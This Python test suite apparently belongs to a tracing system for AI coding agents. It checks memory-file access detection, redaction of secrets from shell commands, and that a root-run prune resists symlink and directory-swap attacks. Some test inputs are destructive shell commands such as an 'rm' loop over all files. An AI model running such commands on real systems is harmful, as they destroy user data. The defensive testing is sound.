        for s in SECRETS + (str(self.home), "sub", "we ird", "workspace", "notes"):
            self.assertNotIn(s, raw)

    def test_claude_bash(self):
        meta = self.claude("Bash", {"command": "sed -i 's/hunter2/x/' ~/agent-memory/b.md && cat ~/agent-memory/MEMORY.md"})
        self.assertEqual((meta["memory_files"], meta["memory_op"], meta["programs"]),
                         (["MEMORY.md", "b.md"], "write", ["sed", "cat"]))
        meta = self.claude("Bash", {"command": "ls -la /tmp"})
        self.assertNotIn("memory_files", meta)
        self.assertNotIn("memory_op", meta)
        self.assertNotIn("hunter2", self.raw())

    def test_shell_commands(self):
        from tracing import memory_files as mf
        m = self.mem
        cases = {
            f"cat {m}/MEMORY.md": (["MEMORY.md"], "read"),
            "cat ~/agent-memory/a.md": (["a.md"], "read"),
            'cat "$HOME/agent-memory/a.md" ${HOME}/agent-memory/b.md': (["a.md", "b.md"], "read"),
            f"cat {self.real}/c.md": (["c.md"], "read"),
            "sed -i 's/a/b/' ~/agent-memory/a.md": (["a.md"], "write"),
            "echo s3cret-plan | tee -a ~/agent-memory/t.md": (["t.md"], "write"),
            "echo hunter2 >> ~/agent-memory/r.md": (["r.md"], "write"),
            "cat <<'EOF' > ~/agent-memory/h.md\nsee ~/agent-memory/no.md\nEOF": (["h.md"], "write"),
            "cp ~/agent-memory/a.md /tmp/a.md": (["a.md"], "read"),
            "cp /tmp/a.md ~/agent-memory/a.md": (["a.md"], "write"),
            "mv ~/agent-memory/a.md ~/agent-memory/b.md": (["a.md", "b.md"], "write"),
            "grep -rn quarterly-salaries ~/agent-memory": (["*"], "read"),
            "ls ~/agent-memory/*.md": (["*"], "read"),
            "bash -lc 'cat ~/agent-memory/z.md'": (["z.md"], "read"),
            "sudo -u agent cat ~/agent-memory/q.md": (["q.md"], "read"),
            "cat ~/agent-memory/../x.md ~/agent-memory/sub/y.md": (["other"], "read"),
        }
        for cmd, (files, op) in cases.items():
            with self.subTest(cmd):
                self.assertEqual(mf.for_command(cmd), {"memory_files": files, "memory_op": op})
        for cmd in ("cat ~/x.md", "ls /tmp", "cd ~/agent-memory && cat MEMORY.md", "echo ~/agent-memory/a.md",
                    "cat 'unbalanced", "git status", ""):
            with self.subTest(cmd):
                self.assertEqual(mf.for_command(cmd), {})
        with unittest.mock.patch.object(mf, "_command", side_effect=RecursionError):
            self.assertEqual(mf.for_command(f"cat {m}/a.md"), {})  # a failure never costs the event

    def test_codex_items(self):
        tracer = codex_trace.Tracer("th-1")
        cmd = {"type": "item.completed", "item": {"id": "item_1", "type": "command_execution", "status": "completed",
                                                  "command": "bash -lc 'cat ~/agent-memory/MEMORY.md'",
                                                  "aggregated_output": "TOPSECRETBODY", "exit_code": 0}}
        write = {"type": "item.completed", "item": {"id": "item_2", "type": "command_execution", "status": "completed",
                                                    "command": "/bin/bash -lc \"printf hunter2 > $HOME/agent-memory/x.md\"",
                                                    "exit_code": 0}}
        change = {"type": "item.completed", "item": {"id": "item_3", "type": "file_change", "status": "completed",
                                                     "changes": [{"path": f"{self.mem}/n.md", "kind": "update"},
                                                                 {"path": str(self.home / "w/s3cret-plan.py"),
                                                                  "kind": "add"}]}}
        other = {"type": "item.completed", "item": {"id": "item_4", "type": "command_execution", "status": "completed",
                                                    "command": "bash -lc 'git status'", "exit_code": 0}}
        for e in (cmd, write, change, other):
            tracer.feed(json.dumps(e))
        a, b, c, d = (e["meta"] for e in self.events())
        self.assertEqual((a["memory_files"], a["memory_op"]), (["MEMORY.md"], "read"))
        self.assertEqual((b["memory_files"], b["memory_op"]), (["x.md"], "write"))
        self.assertEqual((c["memory_files"], c["memory_op"], c["files"]), (["n.md"], "write", 2))
        self.assertEqual(set(d), {"exit_code", "program", "programs", "command_chars"})
        raw = self.raw()
        for s in SECRETS + (str(self.home), "agent-memory"):
            self.assertNotIn(s, raw)


class ShellProgramsTest(unittest.TestCase):
    def test_names_only(self):
        cases = {
            "sudo ra-email --to a@b.c --subject secret": ["ra-email"],
            "sudo -u agent -H ra-drive put x": ["ra-drive"],
            "cd /x && make validate": ["cd", "make"],
            "bash -lc \"git status && ls -la secret\"": ["git", "ls"],
            "X=1 timeout 5 git push": ["git"],
            "env -u A B=2 nice -n 5 python3 -c 'print(1)'": ["python3"],
            "/usr/bin/python3 -I foo.py": ["python3"],
            "/srv/agent/home/workspace/.venv/bin/pytest -q": ["pytest"],
            "./scripts/secret.sh arg": ["(path)"],
            "/srv/agent/home/files/secret-tool": ["(path)"],
            "cat a 2>/dev/null | grep -v x > out.txt": ["cat", "grep"],
            "echo \"unterminated": ["(other)"],
            "$CMD x": ["(other)"],
            "python3 - <<'EOF'\nimport os; print(secret)\nEOF\ngit status": ["python3", "git"],
            "# a comment with secret\nls \\\n  -la": ["ls"],
            "if true; then echo x; fi": ["true", "echo"],
            "for f in *; do rm $f; done": ["for", "rm"],
            "(cd x); ls": ["cd", "ls"],  # `);` is two operators
            "diff <(sort a) <(sort b)": ["diff", "sort", "sort"],
            "sudo --user=alice cat x": ["cat"],
            "stdbuf -oL cat": ["cat"],
            "": [],
        }
        for cmd, want in cases.items():
            self.assertEqual(tracing.shell_programs(cmd), want, cmd)
        self.assertEqual(tracing.main_program(["cd", "export", "make"]), "make")
        self.assertEqual(tracing.main_program(["cd"]), "cd")
        self.assertIsNone(tracing.main_program([]))
        self.assertEqual(len(tracing.shell_programs("; ".join(["ls"] * 50))), 10)

    def test_arguments_never_become_programs(self):
        # each case: (command, programs); none may contain the secret words
        cases = [
            # a trailing comment with an apostrophe, then a multi-line quoted message
            ("git status  # what's changed\ngit commit -m \"Fix login\nhunter2 was the old password\"",
             ["git", "git"]),
            ("echo $'don\\'t' hunter2", ["echo"]),
            # heredoc forms: \EOF, quoted delimiters with non-word characters, <<- with tabs
            ("cat <<\\EOF >x\nhunter2 line\nEOF\nls", ["cat", "ls"]),
            ("cat <<'END-OF-FILE'\nhunter2\nEND-OF-FILE\ngit push", ["cat", "git"]),
            ('cat <<"x.y" | wc -l\nhunter2\nx.y\nls', ["cat", "wc", "ls"]),
            ("cat <<-EOF\n\thunter2\n\tEOF\nls", ["cat", "ls"]),
            ("cat <<EOF\nhunter2\nnever ends", ["cat"]),
            ("cat << | hunter2", ["(other)"]),  # no delimiter: give up
            # quoted operators, ! and arrays
            ("grep '|' quarterly-salaries.csv", ["grep"]),
            ("grep ';' quarterly-salaries.csv && grep '(' hunter2", ["grep", "grep"]),
            ("echo '&&' hunter2 '{' bob", ["echo"]),
            ("test ! hunter2", ["test"]),
            ("names=(hunter2 bob); ls", ["ls"]),
            ("! grep -q x hunter2", ["grep"]),
            ("{ hunter2; }", ["(other)"]),
            # wrapper options with values, unknown options
            ("xargs -a quarterly-salaries.txt rm", ["rm"]),
            ("stdbuf -o L cat", ["cat"]),
            ("sudo --user hunter2 cat", ["cat"]),
            ("sudo --weird hunter2 cat", ["(other)"]),
            ("nice -5 hunter2", ["(other)"]),
            # unparsable: fail closed, nothing after the error is split into commands
            ('echo "unterminated\nhunter2 x', ["(other)"]),
            ("git commit -m 'oops\nhunter2", ["(other)"]),
            # a word that isn't a builtin, one of our tools or on PATH
            ("hunter2 --flag", ["(other)"]),
            ("python3 - <<EOF\nimport os\nEOF\nhunter2", ["python3", "(other)"]),
            ("echo $(cat hunter2) | wc -l", ["echo", "wc"]),
        ]
        for cmd, want in cases:
            got = tracing.shell_programs(cmd)
            self.assertEqual(got, want, cmd)
            for word in SECRETS + ("bob", "alice"):
                self.assertNotIn(word, json.dumps(got), cmd)

    def test_path_meta(self):
        self.assertEqual(tracing.path_meta("/srv/agent/home/files/Report.PDF"), {"ext": "pdf", "depth": 5})
        self.assertEqual(tracing.path_meta(".env"), {"ext": None, "depth": 1})
        self.assertEqual(tracing.path_meta("a/b.tar.gz"), {"ext": "gz", "depth": 2})
        self.assertEqual(tracing.path_meta("x.this-is-not-an-ext"), {"ext": None, "depth": 1})
        self.assertEqual(tracing.path_meta(None), {"ext": None, "depth": None})


class PruneToolsTest(unittest.TestCase):
    def test_tools_files_and_stale_markers(self):
        import datetime
        with tempfile.TemporaryDirectory() as tmp:
            base = pathlib.Path(tmp)
            today = datetime.date(2026, 11, 28)
            (base / "tools/.pending").mkdir(parents=True)
            for days in (0, 91):
                (base / "tools" / f"{today - datetime.timedelta(days=days)}.jsonl").write_text("{}\n")
            old, new = base / "tools/.pending/toolu_old", base / "tools/.pending/toolu_new"
            old.write_text("1")
            new.write_text("1")
            os.utime(old, (time.time() - 2 * 86400,) * 2)
            removed = tracing.prune(base, 90, today)
            self.assertEqual(sorted(p.name for p in removed), ["2026-08-29.jsonl", "toolu_old"])
            self.assertEqual(os.listdir(base / "tools/.pending"), ["toolu_new"])

    def test_symlinked_dirs_are_never_followed(self):
        """prune runs as root on agent-owned dirs: a symlinked .pending, tools/ or turns/ must not let the
        agent point it at files elsewhere (root-only secrets, actions/)."""
        import datetime
        with tempfile.TemporaryDirectory() as tmp:
            base, victim = pathlib.Path(tmp) / "traces", pathlib.Path(tmp) / "secrets"
            victim.mkdir()
            (base / "tools").mkdir(parents=True)
            for name in ("toolu_x", "allowlist", "2020-01-01.jsonl"):
                (victim / name).write_text("keep")
                os.utime(victim / name, (time.time() - 5 * 86400,) * 2)
            (base / "tools/.pending").symlink_to(victim)
            (base / "turns").symlink_to(victim)
            self.assertEqual(tracing.prune(base, 90, datetime.date(2026, 11, 28)), [])
            self.assertEqual(sorted(os.listdir(victim)), ["2020-01-01.jsonl", "allowlist", "toolu_x"])

    def test_dir_swapped_after_opening_is_not_followed(self):
        """Swapping .pending for a symlink while prune runs: prune keeps working on the dir it opened."""
        import datetime
        with tempfile.TemporaryDirectory() as tmp:
            base, victim = pathlib.Path(tmp) / "traces", pathlib.Path(tmp) / "secrets"
            victim.mkdir()
            pending = base / "tools/.pending"
            pending.mkdir(parents=True)
            for d in (pending, victim):
                for name in ("toolu_a", "toolu_b"):
                    (d / name).write_text("1")
                    os.utime(d / name, (time.time() - 5 * 86400,) * 2)
            real_listdir = os.listdir

            def swap_then_list(fd):
                names = real_listdir(fd)
                if "toolu_a" in names and not pending.is_symlink():  # .pending is open: swap it now
                    pending.rename(base / "tools/moved")
                    pending.symlink_to(victim)
                return names

            with unittest.mock.patch("os.listdir", swap_then_list):
                removed = tracing.prune(base, 90, datetime.date(2026, 11, 28))
            self.assertEqual(sorted(p.name for p in removed), ["toolu_a", "toolu_b"])
            self.assertEqual(sorted(os.listdir(victim)), ["toolu_a", "toolu_b"])  # untouched
            self.assertEqual(os.listdir(base / "tools/moved"), [])  # the dir it opened was pruned

    def test_only_regular_marker_files(self):
        import datetime
        with tempfile.TemporaryDirectory() as tmp:
            base = pathlib.Path(tmp)
            pending = base / "tools/.pending"
            pending.mkdir(parents=True)
            (pending / "sub").mkdir()
            (pending / "not a marker").write_text("1")
            target = base / "target"
            target.write_text("1")
            (pending / "toolu_link").symlink_to(target)
            for p in (pending / "not a marker", target):
                os.utime(p, (time.time() - 5 * 86400,) * 2)
            self.assertEqual(tracing.prune(base, 90, datetime.date(2026, 11, 28)), [])
            self.assertTrue(target.exists())

    def test_agentctl_makes_the_tools_dir_for_the_agent(self):
        agentctl = (ROOT / "host/bin/agentctl").read_text()
        body = agentctl[agentctl.index("ensure_traces() {"):]
        body = body[:body.index("\n}\n")]
        self.assertIn('-o "$AGENT_USER" -g "$AGENT_USER" "$TRACES_DIR/turns" "$TRACES_DIR/tools"', body)


if __name__ == "__main__":
    unittest.main()
